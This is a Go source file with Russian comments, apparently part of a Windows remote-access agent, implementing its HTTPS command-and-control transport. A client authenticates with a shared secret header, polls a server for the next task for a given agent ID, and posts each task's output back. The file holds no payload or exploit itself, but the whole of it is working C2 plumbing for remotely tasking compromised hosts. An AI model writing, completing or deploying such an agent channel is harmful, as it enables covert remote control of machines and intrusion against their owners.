//go:build windows

// Package c2 — HTTPS-транспорт агента (poll/result).
package c2

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"time"
)

// Task — задача с сервера.
type Task struct {
	ID   string          `json:"id"`
	Cmd  string          `json:"cmd"`
	Args json.RawMessage `json:"args"`
}

// Str возвращает аргумент как строку (если это строка).
func (t *Task) Str() string {
	if len(t.Args) == 0 {
		return ""
	}
	var s string
	if err := json.Unmarshal(t.Args, &s); err != nil {
		return ""
	}
	return s
}

// Result — ответ на задачу.
type Result struct {
	TaskID string `json:"task_id"`
	Output any    `json:"output,omitempty"`
	Error  string `json:"error,omitempty"`
}

type nextResp struct {
	Task *Task `json:"task"`
}

// Client — базовый HTTPS-клиент C2.
type Client struct {
	base   string
	secret string
	http   *http.Client
}

func New(base, secret string) *Client {
	return &Client{
		base:   base,
		secret: secret,
		http: &http.Client{
			Timeout: 30 * time.Second,
			Transport: &http.Transport{
				MaxIdleConns:        4,
				IdleConnTimeout:     90 * time.Second,
				TLSHandshakeTimeout: 10 * time.Second,
			},
		},
	}
}

func (c *Client) do(method, path string, body any, out any) error {
	var rd io.Reader
	if body != nil {
		raw, err := json.Marshal(body)
		if err != nil {
			return err
		}
		rd = bytes.NewReader(raw)
	}
	req, err := http.NewRequest(method, c.base+path, rd)
	if err != nil {
		return err
	}
	req.Header.Set("X-Secret", c.secret)
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		msg, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		return fmt.Errorf("%s %s: %d %s", method, path, resp.StatusCode, bytes.TrimSpace(msg))
	}
	if out == nil {
		_, _ = io.Copy(io.Discard, resp.Body)
		return nil
	}
	return json.NewDecoder(resp.Body).Decode(out)
}

func (c *Client) PostJSON(path string, body any, out any) error {
	return c.do(http.MethodPost, path, body, out)
}

func (c *Client) PostResult(r Result) error {
	return c.do(http.MethodPost, "/api/result", r, nil)
}

// NextTask забирает следующую задачу или nil.
func (c *Client) NextTask(agentID string) (*Task, error) {
	var out nextResp
	if err := c.do(http.MethodGet, "/api/task/"+agentID, nil, &out); err != nil {
		return nil, err
	}
	return out.Task, nil
}
